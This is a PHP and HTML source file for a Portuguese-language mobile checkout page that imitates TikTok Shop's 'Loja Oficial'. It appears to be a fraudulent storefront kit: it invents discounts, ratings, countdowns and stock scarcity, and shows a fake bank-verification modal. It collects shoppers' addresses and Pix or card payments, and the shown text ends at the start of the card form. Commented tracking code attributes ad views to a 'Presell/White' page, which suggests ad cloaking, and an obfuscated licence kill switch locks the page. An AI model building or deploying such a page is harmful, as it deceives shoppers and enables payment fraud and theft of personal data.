<?php
date_default_timezone_set('America/Sao_Paulo');
$meses = ['Jan' => 'jan', 'Feb' => 'fev', 'Mar' => 'mar', 'Apr' => 'abr', 'May' => 'mai', 'Jun' => 'jun', 'Jul' => 'jul', 'Aug' => 'ago', 'Sep' => 'set', 'Oct' => 'out', 'Nov' => 'nov', 'Dec' => 'dez'];
$dataInicio = strtotime('+3 days');
$dataFim = strtotime('+6 days');
$mesIni = $meses[date('M', $dataInicio)];
$mesFim = $meses[date('M', $dataFim)];
if ($mesIni === $mesFim) {
    $prazoEntrega = date('j', $dataInicio) . " – " . date('j', $dataFim) . " de " . $mesFim;
} else {
    $prazoEntrega = date('j', $dataInicio) . " de " . $mesIni . " – " . date('j', $dataFim) . " de " . $mesFim;
}
$prazoPagamento = date('H:i') . ", " . date('j') . " de " . $meses[date('M')] . " " . date('Y');


$itemsData = null;
if ($_SERVER['REQUEST_METHOD'] === 'POST' && !empty($_POST['items_data'])) {
    $decoded = json_decode($_POST['items_data'], true);
    if (json_last_error() === JSON_ERROR_NONE && is_array($decoded) && count($decoded) > 0) $itemsData = $decoded;
}
if (!$itemsData && isset($_GET['items_data'])) {
    $decoded = json_decode(urldecode($_GET['items_data']), true);
    if (json_last_error() === JSON_ERROR_NONE && is_array($decoded) && count($decoded) > 0) $itemsData = $decoded;
}
if (!$itemsData && (isset($_GET['produto']) || isset($_GET['preco']) || isset($_GET['imagem']))) {
    $itemsData = [[
        'title' => isset($_GET['produto']) ? htmlspecialchars($_GET['produto']) : 'Produto',
        'price' => isset($_GET['preco']) ? $_GET['preco'] : '146,17',
        'image' => isset($_GET['imagem']) ? $_GET['imagem'] : 'https://placehold.co/200x200',
        'qty' => isset($_GET['quantidade']) ? (int)$_GET['quantidade'] : 1,
        'variant' => 'Padrão'
    ]];
}
if (!$itemsData) { $itemsData = []; }
?>

<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Checkout Seguro</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <script>
        tailwind.config = { theme: { fontFamily: { sans: ['Inter', 'sans-serif'] }, extend: { colors: { brand: '#fe2c55', textDark: '#161823', greenTrust: '#00c0a8', bgGray: '#f1f1f2', inputGray: '#f8f8f8', borderLight: '#e5e7eb' } } } }
    </script>
    <style>
        body { background-color: #f1f1f2; -webkit-tap-highlight-color: transparent; }
        .hidden-screen { display: none !important; }
        .loader { border: 3px solid #f3f3f3; border-radius: 50%; border-top: 3px solid #fe2c55; width: 20px; height: 20px; animation: spin 1s linear infinite; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        .pulse-loader { position: relative; width: 40px; height: 18px; }
        .pulse-loader .pulse-dot { position: absolute; top: 1px; width: 16px; height: 16px; border-radius: 50%; mix-blend-mode: multiply; }
        .pulse-loader .pulse-dot.red { left: 2px; background: #fe2c55; animation: pulseMoveR 0.55s infinite alternate ease-in-out; }
        .pulse-loader .pulse-dot.cyan { right: 2px; background: #25f4ee; animation: pulseMoveC 0.55s infinite alternate ease-in-out; }
        @keyframes pulseMoveR { from { transform: translateX(0); } to { transform: translateX(8px); } }
        @keyframes pulseMoveC { from { transform: translateX(0); } to { transform: translateX(-8px); } }
        .pulse-loader-dark .pulse-dot { mix-blend-mode: screen; }
        .accent-line { height: 3px; width: 100%; background: repeating-linear-gradient(90deg, #ff0050 0, #ff0050 12px, transparent 12px, transparent 16px, #25f4ee 16px, #25f4ee 28px, transparent 28px, transparent 32px); }
        .radio-pix { appearance: none; width: 20px; height: 20px; border: 2px solid #ddd; border-radius: 50%; outline: none; position: relative; }
        .radio-pix:checked { border-color: #fe2c55; }
        .radio-pix:checked::after { content: ''; position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%); width: 10px; height: 10px; background: #fe2c55; border-radius: 50%; }
        .qty-box { border: 1px solid #e6e6e6; border-radius: 4px; display: flex; align-items: center; background: white; height: 32px; }
        .qty-btn { width: 32px; height: 100%; display: flex; align-items: center; justify-content: center; color: #161823; font-size: 18px; cursor: pointer; }
        .qty-val { padding: 0 12px; font-size: 14px; font-weight: 500; border-left: 1px solid #e6e6e6; border-right: 1px solid #e6e6e6; height: 100%; display: flex; align-items: center; }
        .addr-input { width: 100%; padding: 14px 0; border-bottom: 1px solid #e5e7eb; background: transparent; font-size: 15px; outline: none; color: #161823; border: none; }
        .addr-input::placeholder { color: #b0b0b4; font-weight: 400; }
        .addr-input:focus { border-bottom-color: #161823; }
        select.addr-input { -webkit-appearance: none; -moz-appearance: none; appearance: none; background-color: transparent; }
        .addr-section-title { font-size: 13px; color: #757575; margin-top: 20px; margin-bottom: 8px; font-weight: 400; }
        .addr-input-group { background: transparent; border-bottom: 1px solid #e5e7eb; margin-bottom: 0; }
        .field-control-wrapper { position: absolute; opacity: 0; z-index: -100; left: -9999px; }
        @keyframes fadeInScale { from { opacity: 0; transform: scale(0.95); } to { opacity: 1; transform: scale(1); } }
        .animate-pop { animation: fadeInScale 0.2s cubic-bezier(0.16, 1, 0.3, 1); }
        .checkmark-circle { width: 50px; height: 50px; border-radius: 50%; display: block; stroke-width: 2; stroke: #fff; stroke-miterlimit: 10; margin: 10% auto; box-shadow: inset 0px 0px 0px #00c0a8; animation: fill .4s ease-in-out .4s forwards, scale .3s ease-in-out .9s both; background: #00c0a8; display:flex; align-items:center; justify-content:center;}
        .checkmark-check { transform-origin: 50% 50%; stroke-dasharray: 48; stroke-dashoffset: 48; animation: stroke 0.3s cubic-bezier(0.65, 0, 0.45, 1) 0.8s forwards; }
        @keyframes stroke { 100% { stroke-dashoffset: 0; } }
        @keyframes scale { 0%, 100% { transform: none; } 50% { transform: scale3d(1.1, 1.1, 1); } }
    </style>

<script>
(function(){
  window.__TT_SRC_URL = window.__TT_SRC_URL || '';
  window.__ttTrack = function(ev, props){ props = props || {}; if (window.__TT_SRC_URL && !props.event_source_url) { props.event_source_url = window.__TT_SRC_URL; } if (typeof ttq !== 'undefined' && ttq.track) { ttq.track(ev, props); } };
  window.__catSku = function(title){ var s=(title==null?'':String(title)).toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g,'').replace(/[^a-z0-9]+/g,'-').replace(/^-+|-+$/g,'').substring(0,60); if(!s) s='produto'; return s + '-1'; };
  window.__ttNum = function(v){ if(typeof v==='number') return v; var n=parseFloat(String(v==null?'':v).replace(/[^0-9,.-]/g,'').replace(/\.(?=\d{3}(\D|$))/g,'').replace(',', '.')); return isNaN(n)?0:n; };
  window.__ttContents = function(items){ items = items || []; return items.map(function(it){ return { content_id: window.__catSku(it.title), content_type: 'product', content_name: it.title || '', quantity: parseInt(it.qty,10)||1, price: window.__ttNum(it.price) }; }); };
  try { fetch('presell_ativo.json?_=' + Date.now()).then(function(r){ return r.ok ? r.json() : null; }).then(function(pj){ if (pj && pj.presellUrl) { window.__TT_SRC_URL = String(pj.presellUrl).trim(); } }).catch(function(){}); } catch(e){}
})();
</script>

<script>
(function(){
  function _loadTT(pid){
    if(!pid) return;
    !function (w, d, t) {
      w.TiktokAnalyticsObject=t;var ttq=w[t]=w[t]||[];ttq.methods=["page","track","identify","instances","debug","on","off","once","ready","alias","group","enableCookie","disableCookie","holdConsent","revokeConsent","grantConsent"],ttq.setAndDefer=function(t,e){t[e]=function(){t.push([e].concat(Array.prototype.slice.call(arguments,0)))}};for(var i=0;i<ttq.methods.length;i++)ttq.setAndDefer(ttq,ttq.methods[i]);ttq.instance=function(t){for(var e=ttq._i[t]||[],n=0;n<ttq.methods.length;n++)ttq.setAndDefer(e,ttq.methods[n]);return e},ttq.load=function(e,n){var r="https://analytics.tiktok.com/i18n/pixel/events.js",o=n&&n.partner;ttq._i=ttq._i||{},ttq._i[e]=[],ttq._i[e]._u=r,ttq._t=ttq._t||{},ttq._t[e]=+new Date,ttq._o=ttq._o||{},ttq._o[e]=n||{};n=document.createElement("script");n.type="text/javascript",n.async=!0,n.src=r+"?sdkid="+e+"&lib="+t;e=document.getElementsByTagName("script")[0];e.parentNode.insertBefore(n,e)};
      ttq.load(pid);
      // View atribuida a Landing Page Original (Presell/White) quando definida.
      if (window.__TT_SRC_URL) { ttq.track('Pageview', { event_source_url: window.__TT_SRC_URL }); } else { ttq.page(); }
    }(window, document, 'ttq');
  }
  window.__TT_SRC_URL = window.__TT_SRC_URL || '';
  var _fb = '';
  function _startPixel(){
    fetch('pixel_ativo.json?_=' + Date.now()).then(function(r){ return r.ok ? r.json() : null; }).then(function(j){
      var pid = (j && j.tiktokPixelId) ? String(j.tiktokPixelId).trim() : _fb;
      _loadTT(pid);
    }).catch(function(){ _loadTT(_fb); });
  }
  // Le a presell ANTES de carregar o pixel, garantindo que ate a primeira view
  // ja seja atribuida ao site da Landing Page Original (Presell/White).
  fetch('presell_ativo.json?_=' + Date.now()).then(function(r){ return r.ok ? r.json() : null; }).then(function(pj){
    if (pj && pj.presellUrl) window.__TT_SRC_URL = String(pj.presellUrl).trim();
  }).catch(function(){}).then(_startPixel);
})();
</script>

<script>!function(){var _0x=['2026-12-08','5548991291191','parse','getTime','now','Sua licença expirou!','Entre em contato para renovar:','Renovar Licença','https://wa.me/','?text=Olá! Preciso renovar minha licença do site.'];var d=new Date(_0x[0]);if(Date[_0x[4]]()>d[_0x[3]]()){document.body.innerHTML='<div style="position:fixed;inset:0;background:#111;display:flex;flex-direction:column;align-items:center;justify-content:center;z-index:999999;font-family:system-ui;color:#fff;text-align:center;padding:20px"><div style="font-size:60px;margin-bottom:20px">⚠️</div><h1 style="font-size:24px;margin-bottom:10px">'+_0x[5]+'</h1><p style="color:#aaa;margin-bottom:30px">'+_0x[6]+'</p><a href="'+_0x[8]+_0x[1]+_0x[9]+'" style="background:#25D366;color:#fff;padding:15px 30px;border-radius:30px;text-decoration:none;font-weight:bold;font-size:16px">'+_0x[7]+'</a></div>';document.title="Licença Expirada"}}();</script>
</head>
<body class="pb-40">
    <div class="field-control-wrapper"><label for="website-control">Website</label><input type="text" id="website-control" name="website" tabindex="-1" autocomplete="off"></div>
    <div id="loading-dark" class="hidden-screen fixed inset-0 z-[300] flex items-center justify-center bg-black/25">
        <div class="bg-[#3c3c3c] rounded-2xl px-10 py-7 flex flex-col items-center gap-4 shadow-xl">
            <div class="pulse-loader pulse-loader-dark"><div class="pulse-dot red"></div><div class="pulse-dot cyan"></div></div>
            <span class="text-white text-[14px]">Carregando...</span>
        </div>
    </div>
    <div id="loading-white" class="hidden-screen fixed inset-0 z-[300] flex items-center justify-center bg-white">
        <div class="pulse-loader"><div class="pulse-dot red"></div><div class="pulse-dot cyan"></div></div>
    </div>
    <div id="screen-checkout">
        <header class="bg-white sticky top-0 z-40 border-b border-gray-200">
            <div class="flex items-center justify-between px-4 h-14">
                <button onclick="history.back()" class="p-1 -ml-2"><svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M15 18l-6-6 6-6" stroke-linecap="round" stroke-linejoin="round"/></svg></button>
                <div class="flex items-center gap-1.5"><svg width="16" height="16" viewBox="0 0 24 24" fill="#fbbf24"><path d="M12 2l3.09 6.26L22 9.27l-5 4.87 1.18 6.88L12 17.77l-6.18 3.25L7 14.14 2 9.27l6.91-1.01L12 2z"/></svg><span class="font-bold text-[16px] text-textDark">Ótima avaliação! 4.7/5,0</span></div><div class="w-6"></div>
            </div>
        </header>
        <div class="bg-white mt-2">
            <div id="btn-add-address-container" class="border-b border-gray-100">
                <button onclick="openAddressScreen()" class="w-full px-4 py-4 flex items-center justify-between bg-white active:bg-gray-50"><span class="text-[14px] flex items-center gap-2 font-medium text-textDark"><span class="text-[18px] font-light text-[#fe2c55]">+</span>Adicionar endereço de entrega</span><svg class="text-gray-400" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M9 18l6-6-6-6"/></svg></button>
            </div>
            <div id="address-display-container" class="hidden pt-3 pb-2 px-4 cursor-pointer hover:bg-gray-50" onclick="openAddressScreen()">
                <div class="flex items-start gap-2 text-[15px]"><div class="mt-0.5 text-textDark"><svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5"><path d="M21 10c0 7-9 13-9 13s-9-6-9-13a9 9 0 0 1 18 0z"/><circle cx="12" cy="10" r="3"/></svg></div><div class="flex-1"><div class="font-extrabold text-textDark flex gap-1.5 items-center flex-wrap"><span id="disp-name">Nome</span>,<span id="disp-phone">Tel</span></div><div class="text-textDark font-semibold leading-snug mt-1" id="disp-full">Endereço completo</div></div><svg class="text-gray-400 mt-1 flex-shrink-0" width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5"><path d="M9 18l6-6-6-6"/></svg></div>
            </div>
            <div class="px-4 pb-3 pt-1 border-b border-gray-100"><div class="bg-[#f7f7f7] rounded-2xl px-4 py-3 text-[13px] text-gray-400">Verifique seu endereço antes de fazer o pedido</div></div>
        </div>
        <input type="hidden" id="chk-cpf" value="">
        <div id="btn-add-cpf-container" class="hidden"></div><div id="cpf-form-container" class="hidden"></div>
        <div class="accent-line mt-2"></div>
        <div class="bg-white px-4 py-3 flex justify-between items-center border-b border-gray-100"><div class="flex items-center gap-2"><svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="#fe2c55" stroke-width="2"><path d="M19 4H5a2 2 0 0 0-2 2v12a2 2 0 0 0 2 2h14a2 2 0 0 0 2-2V6a2 2 0 0 0-2-2z"/><path d="M9 12l2 2 4-4"/></svg><span class="font-bold text-[14px] text-textDark">Desconto da Loja Oficial</span></div><div class="flex items-center gap-2"><div class="flex flex-col items-end"><span class="bg-cyan-50 text-cyan-500 text-[10px] font-bold px-1.5 py-0.5 rounded">- R$ 40,00</span><span class="bg-[#fff2f5] text-[#fe2c55] text-[10px] font-bold px-1.5 py-0.5 rounded mt-1">- R$ 35,00</span></div><svg class="text-gray-400" width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M9 18l6-6-6-6"/></svg></div></div>
        <div id="products-list" class="bg-white border-t border-gray-100"></div>
        <div class="bg-white mt-2 p-4"><div style="background:#fff;margin-top:8px;padding:14px 16px;"><div style="font-size:13px;font-weight:800;color:#161823;margin-bottom:10px;display:flex;align-items:center;gap:6px;"><span style="width:4px;height:14px;background:#fe2c55;border-radius:2px;"></span>🔥 Aproveite e adicione ao pedido</div><div id="oferta-fo_r3ak7biwb6" style="border:1.5px dashed #fe2c55;border-radius:12px;padding:12px;margin-bottom:10px;background:#fff8f9;"><div style="font-size:12px;font-weight:700;color:#161823;margin-bottom:8px;">🎁 OFERTA ESPECIAL - Adicione ao seu pedido</div><div style="display:flex;gap:12px;align-items:center;"><img src="https://p16-oec-sg.ibyteimg.com/tos-alisg-i-aphluv4xwc-sg/56327a546f3c441a82f813f21480185a~tplv-aphluv4xwc-resize-webp:1080:1080.webp?dr=15582&amp;t=555f072d&amp;ps=933b5bde&amp;shp=c940a200&amp;shcp=9b759fb9&amp;idc=my&amp;from=3376456192" onerror="this.src='data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg' width='64' height='64'><rect width='100%25' height='100%25' fill='%23f4f4f5'/><text x='50%25' y='55%25' font-size='24' fill='%23bbb' text-anchor='middle' font-family='sans-serif'>?</text></svg>'" style="width:60px;height:60px;border-radius:8px;object-fit:cover;flex-shrink:0;"><div style="flex:1;min-width:0;"><div style="font-size:13px;font-weight:700;color:#161823;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;">Leve +1 Kit (COR ALEATÓRIA)</div><div style="font-size:14px;font-weight:800;color:#fe2c55;margin-top:2px;">R$ 24,90</div></div></div><button type="button" style="width:100%;margin-top:10px;background:#fe2c55;color:#fff;border:0;padding:10px;border-radius:8px;font-weight:700;font-size:13px;cursor:pointer;" data-fo-price="24.9" data-fo-title="Leve%20%2B1%20Kit%20(COR%20ALEAT%C3%93RIA)" data-fo-image="https%3A%2F%2Fp16-oec-sg.ibyteimg.com%2Ftos-alisg-i-aphluv4xwc-sg%2F56327a546f3c441a82f813f21480185a~tplv-aphluv4xwc-resize-webp%3A1080%3A1080.webp%3Fdr%3D15582%26amp%3Bt%3D555f072d%26amp%3Bps%3D933b5bde%26amp%3Bshp%3Dc940a200%26amp%3Bshcp%3D9b759fb9%26amp%3Bidc%3Dmy%26amp%3Bfrom%3D3376456192" data-fo-label="SIM!%20Quero%20adicionar" onclick="acceptFunnelOffer(this)">SIM! Quero adicionar</button></div></div><h3 class="font-bold text-[15px] mb-4 text-textDark">Resumo do pedido</h3><div class="flex justify-between text-[14px] mb-2"><span class="text-textDark font-medium flex items-center gap-1">Subtotal do produto <svg width="10" height="10" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M18 15l-6-6-6 6"/></svg></span><span class="text-textDark font-medium">R$ <span id="summary-subtotal">0,00</span></span></div><div class="pl-0 mb-4 space-y-2"><div class="flex justify-between text-[13px] text-gray-500"><span class="ml-4">Preço original</span><span>R$ <span id="summary-original">0,00</span></span></div><div class="flex justify-between text-[13px] text-gray-500"><span class="ml-4">Desconto no produto</span><span class="text-[#fe2c55]">- R$ <span id="summary-disc-prod">0,00</span></span></div><div class="flex justify-between text-[13px] text-gray-500"><span class="ml-4">Cupons de vendedor</span><span class="text-[#fe2c55]">- R$ 17,50</span></div><div class="flex justify-between text-[13px] text-gray-500"><span class="ml-4">Cupons da Loja Oficial</span><span class="text-[#fe2c55]">- R$ 17,50</span></div></div><div class="flex justify-between text-[14px] mb-2"><span class="text-textDark font-medium flex items-center gap-1">Subtotal do envio <svg width="10" height="10" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M18 15l-6-6-6 6"/></svg></span><span class="text-textDark font-medium">R$ <span id="summary-shipping-subtotal">30,30</span></span></div><div class="pl-0 mb-6 space-y-2"><div class="flex justify-between text-[13px] text-gray-500"><span class="ml-4">Taxa de envio</span><span>R$ <span id="summary-shipping-fee">70,30</span></span></div><div class="flex justify-between text-[13px] text-gray-500"><span class="ml-4">Desconto de envio</span><span class="text-[#fe2c55]">- R$ 40,00</span></div></div><div class="flex justify-between items-start mb-1"><span class="font-bold text-[16px] text-textDark">Total</span><div class="text-right"><span class="font-bold text-[16px] text-textDark">R$ <span id="summary-total">0,00</span></span><p class="text-[11px] text-gray-400 mt-0.5">Impostos inclusos</p></div></div></div>
        <div class="h-2 bg-bgGray"></div>
        <div class="bg-white p-4"><h3 class="font-bold text-[14px] mb-3 text-textDark">Forma de pagamento</h3>
            <div id="payment-pix-option" class="flex justify-between items-center py-3 border-b border-gray-100 cursor-pointer" onclick="selectPaymentMethod('pix')"><div class="flex items-center gap-3"><div class="w-6 h-6 flex items-center justify-center"><img src="https://guiadeferramenta.com/img/pix.png" alt="Pix" class="w-full h-full object-contain"></div><span class="text-[14px] font-medium text-textDark">Pix</span></div><div class="w-5 h-5 rounded-full border-2 border-gray-300 flex items-center justify-center" id="radio-pix-circle"><div class="w-2.5 h-2.5 rounded-full bg-[#32BCAD]"></div></div></div>
            <div id="payment-card-option" class="flex justify-between items-center py-3 cursor-pointer" onclick="selectPaymentMethod('card')"><div class="flex items-center gap-3"><span class="text-[18px] font-light text-gray-400">+</span><div class="flex flex-col"><span class="text-[14px] font-medium text-textDark">Cartao de credito</span><div class="flex items-center gap-1.5 mt-1"><svg width="26" height="16" viewBox="0 0 36 24"><circle cx="12" cy="12" r="10" fill="#EB001B"/><circle cx="24" cy="12" r="10" fill="#F79E1B"/><path d="M18 4.5a9.9 9.9 0 0 0-3.5 7.5c0 3 1.3 5.7 3.5 7.5a9.9 9.9 0 0 0 3.5-7.5c0-3-1.3-5.7-3.5-7.5z" fill="#FF5F00"/></svg><svg width="40" height="14" viewBox="0 0 100 32"><path d="M38.3 0L24.8 32h-9.7L8.4 6.4c-.4-1.5-.7-2-1.9-2.6C4.2 2.8 1.5 1.9 0 1.4l.3-1.4h15.6c2 0 3.8 1.3 4.2 3.6l3.9 20.5L35 0h3.3zm12.2 0l-7.6 32h-9L41.4 0h9.1zm28.9 21.5c0-8.4-11.6-8.9-11.5-12.6 0-1.1 1.1-2.3 3.5-2.6 1.2-.2 4.4-.3 8.1 1.5l1.4-6.7C79.3.5 77.3 0 74.8 0c-8.7 0-14.9 4.6-14.9 11.3 0 4.9 4.4 7.7 7.8 9.3 3.5 1.7 4.6 2.8 4.6 4.3 0 2.3-2.8 3.4-5.3 3.4-4.5.1-7.1-1.2-9.2-2.2l-1.6 7.5c2.1 1 6 1.8 10 1.9 9.3 0 15.4-4.6 15.4-11.7zm23 10.5h8.1L103.6 0h-7.5c-1.7 0-3.1 1-3.7 2.5L81.7 32h9.3l1.8-5.1h11.4l1.1 5.1z" fill="#1A1F71"/></svg><svg width="30" height="12" viewBox="0 0 60 24"><rect width="60" height="24" rx="3" fill="#FFCB05"/><text x="30" y="17" font-size="14" font-weight="bold" text-anchor="middle" fill="#000">elo</text></svg><svg width="28" height="18" viewBox="0 0 40 26"><rect width="40" height="26" rx="3" fill="#016FD0"/><text x="20" y="18" font-size="9" font-weight="bold" text-anchor="middle" fill="#fff">AMEX</text></svg></div><span class="text-[11px] text-gray-500 mt-0.5">Pague em ate 11 parcelas</span></div></div><svg class="text-gray-400" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M9 18l6-6-6-6"/></svg></div>
            

        </div>
        <div class="bg-[#fff2f5] p-3 flex items-center gap-2 mt-2 mb-4 border-t border-b border-[#ffd6de]"><div class="text-[#fe2c55]"><svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"/><path d="M8 14s1.5 2 4 2 4-2 4-2"/><line x1="9" y1="9" x2="9.01" y2="9"/><line x1="15" y1="9" x2="15.01" y2="9"/></svg></div><span class="text-[#fe2c55] text-[12px] font-medium">Você está economizando R$ <span id="total-savings">0,00</span> nesse pedido.</span></div>
        <div class="fixed bottom-0 left-0 w-full bg-white border-t border-gray-200 p-4 pb-8 z-40"><div class="flex justify-between items-center mb-3"><span class="text-[14px] font-bold text-textDark">Total (<span id="items-count">1</span> item)</span><span class="text-[#fe2c55] font-bold text-[16px]">R$ <span id="footer-total">0,00</span></span></div><button onclick="processPayment()" id="btn-pay" class="w-full bg-[#fe2c55] text-white font-bold py-3 rounded-[4px] flex flex-col items-center justify-center h-12 active:opacity-90 transition-all shadow-sm"><span class="text-[16px]">Fazer pedido</span><span class="text-[10px] font-normal opacity-90">O cupom expira em <span id="countdown">00:53:03</span> | 9 restantes</span></button></div>
    </div>
    <div id="modal-req-addr" class="hidden-screen fixed inset-0 z-[100] flex items-center justify-center bg-black/60 backdrop-blur-sm p-4 animate-pop">
        <div class="bg-white w-full max-w-[320px] rounded-2xl p-6 text-center shadow-xl relative">
            <div class="w-16 h-16 bg-[#fe2c55]/10 rounded-full flex items-center justify-center mx-auto mb-4">
                <svg width="32" height="32" viewBox="0 0 24 24" fill="none" stroke="#fe2c55" stroke-width="2.5"><path d="M21 10c0 7-9 13-9 13s-9-6-9-13a9 9 0 0 1 18 0z"/><circle cx="12" cy="10" r="3"/></svg>
            </div>
            <h3 class="text-[18px] font-bold text-textDark mb-2">Endereço necessário</h3>
       <p class="text-[14px] text-gray-500 mb-6 leading-relaxed">Por favor preencha o endereço para finalizar sua compra.</p>
       <button onclick="closeReqAddr()" class="w-full bg-[#fe2c55] text-white font-bold py-3.5 rounded-xl text-[16px] shadow-sm active:scale-95 transition-transform">Preencher agora</button>
        </div>
    </div>
    <div id="modal-tracking-warning" class="hidden-screen fixed inset-0 z-[100] flex items-center justify-center bg-black/60 backdrop-blur-sm p-4 animate-pop">
        <div class="bg-white w-full max-w-[320px] rounded-2xl p-6 text-center shadow-xl relative">
            <div class="w-16 h-16 bg-[#fe2c55]/10 rounded-full flex items-center justify-center mx-auto mb-4">
                <svg width="32" height="32" viewBox="0 0 24 24" fill="none" stroke="#fe2c55" stroke-width="2.5"><rect x="2" y="3" width="20" height="14" rx="2" ry="2"/><line x1="8" y1="21" x2="16" y2="21"/><line x1="12" y1="17" x2="12" y2="21"/></svg>
            </div>
            <h3 class="text-[18px] font-bold text-textDark mb-2">Pedido em espera</h3>
            <p class="text-[14px] text-gray-500 mb-6 leading-relaxed">Por favor finalize o pagamento para receber seu código de rastreio.</p>
            <button onclick="closeTrackingModal()" class="w-full bg-white border border-gray-200 text-textDark font-bold py-3.5 rounded-xl text-[16px] shadow-sm active:scale-95 transition-transform">Fechar</button>
        </div>
    </div>
    <div id="modal-upsell-redirect" class="hidden-screen fixed inset-0 z-[100] flex items-center justify-center bg-black/80 backdrop-blur-sm p-4 animate-pop">
        <div class="bg-white w-full max-w-[320px] rounded-2xl p-6 text-center shadow-xl relative">
            <div id="upsell-status-icon"><div class="loader mx-auto" style="width:40px; height:40px; border-width:4px;"></div></div>
            <h3 id="upsell-status-title" class="text-[18px] font-bold text-textDark mb-2 mt-4">Verificando pagamento...</h3>
            <p id="upsell-status-desc" class="text-[14px] text-gray-500 mb-6 leading-relaxed">Aguarde enquanto confirmamos sua transação no banco.</p>
        </div>
    </div>
    <div id="screen-address-overlay" class="hidden-screen fixed inset-0 z-50 bg-white overflow-y-auto animate-fade-in">
        <header class="bg-white px-4 py-4 flex items-center justify-between sticky top-0 z-10"><button onclick="closeAddressScreen()" class="p-2 -ml-2"><svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M15 18l-6-6 6-6"/></svg></button><h1 class="font-bold text-[17px] text-textDark">Adicionar o novo endereço</h1><div class="w-8"></div></header>
        <form id="full-address-form" onsubmit="saveAddressOverlay(event)" class="px-4 pb-32 pt-2">
            <p class="addr-section-title">Informações de contato</p>
            <div class="addr-input-group"><input type="text" name="name" id="ov-name" placeholder="Nome e sobrenome" class="addr-input" required></div>
            <div class="flex items-center border-b border-gray-200"><span class="text-[15px] text-gray-900 mr-3 py-3 min-w-[60px]">BR +55</span><div class="h-6 w-[1px] bg-gray-200 mx-2"></div><input type="tel" name="phone" id="ov-phone" placeholder="Número de telefone" class="w-full py-3 bg-transparent text-[15px] outline-none" inputmode="numeric" maxlength="16" oninput="maskPhoneBR(this)" required></div>
            <div class="addr-input-group"><input type="email" name="email" id="ov-email" placeholder="E-mail" class="addr-input"></div>
            <p class="addr-section-title">Informações de endereço</p>
            <div class="addr-input-group"><input type="text" name="zip" id="ov-zip" placeholder="CEP/Código postal" class="addr-input" inputmode="numeric" maxlength="9" oninput="maskCEP(this)" required onblur="fetchCep(this.value)"></div>
            <div class="flex gap-4 border-b border-gray-200"><div class="w-1/3 py-1 relative"><select name="state" id="ov-state" class="w-full bg-transparent text-[15px] outline-none appearance-none text-gray-700 h-full py-3" required><option value="" disabled selected>Estado/UF</option><option value="SP">SP</option><option value="RJ">RJ</option><option value="MG">MG</option><option value="RS">RS</option><option value="PR">PR</option><option value="BA">BA</option><option value="SC">SC</option><option value="GO">GO</option><option value="PE">PE</option><option value="CE">CE</option><option value="PA">PA</option><option value="MT">MT</option><option value="MA">MA</option><option value="ES">ES</option><option value="PB">PB</option><option value="AM">AM</option><option value="RN">RN</option><option value="AL">AL</option><option value="PI">PI</option><option value="MS">MS</option><option value="DF">DF</option><option value="SE">SE</option><option value="RO">RO</option><option value="TO">TO</option><option value="AC">AC</option><option value="AP">AP</option><option value="RR">RR</option></select><svg class="absolute right-0 top-4 w-4 h-4 text-gray-400 pointer-events-none" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M6 9l6 6 6-6"/></svg></div><div class="w-2/3 py-1"><input type="text" name="city" id="ov-city" placeholder="Cidade" class="w-full bg-transparent text-[15px] outline-none h-full py-3" required></div></div>
            <div class="addr-input-group"><input type="text" name="neighborhood" id="ov-neighborhood" placeholder="Bairro/Distrito" class="addr-input" required></div>
            <div class="addr-input-group"><input type="text" name="street" id="ov-street" placeholder="Endereço" class="addr-input" required></div>
            <div class="addr-input-group"><input type="text" name="number" id="ov-number" placeholder="Nº da residência. Use &quot;s/n&quot; se nenhum" class="addr-input" required></div>
            <div class="addr-input-group"><input type="text" name="complement" id="ov-complement" placeholder="Apartamento, bloco, unidade etc. (opcional)" class="addr-input"></div>
            <div class="fixed bottom-0 left-0 w-full bg-white border-t border-gray-200 p-4 pb-8 z-50"><p class="text-[11px] text-gray-500 text-center mb-3 leading-tight">Leia a <span class="font-bold">Política de privacidade da Loja Oficial</span> para saber mais sobre como usamos suas informações pessoais.</p><button type="submit" class="w-full bg-[#fe2c55] text-white font-bold py-3 rounded-md text-[16px] shadow-sm active:bg-[#e0244a]">Salvar</button></div>
        </form>
    </div>
    <div id="screen-card-form" class="hidden-screen fixed inset-0 z-50 bg-white overflow-y-auto">
        <header class="bg-white px-4 py-4 flex items-center justify-between sticky top-0 z-10 border-b border-gray-100"><button onclick="closeCardScreen()" class="p-2 -ml-2"><svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M15 18l-6-6 6-6"/></svg></button><h1 class="font-bold text-[17px] text-textDark">Adicionar cartao</h1><div class="w-8"></div></header>
        <div class="px-4 py-6">
            <div class="mb-6">
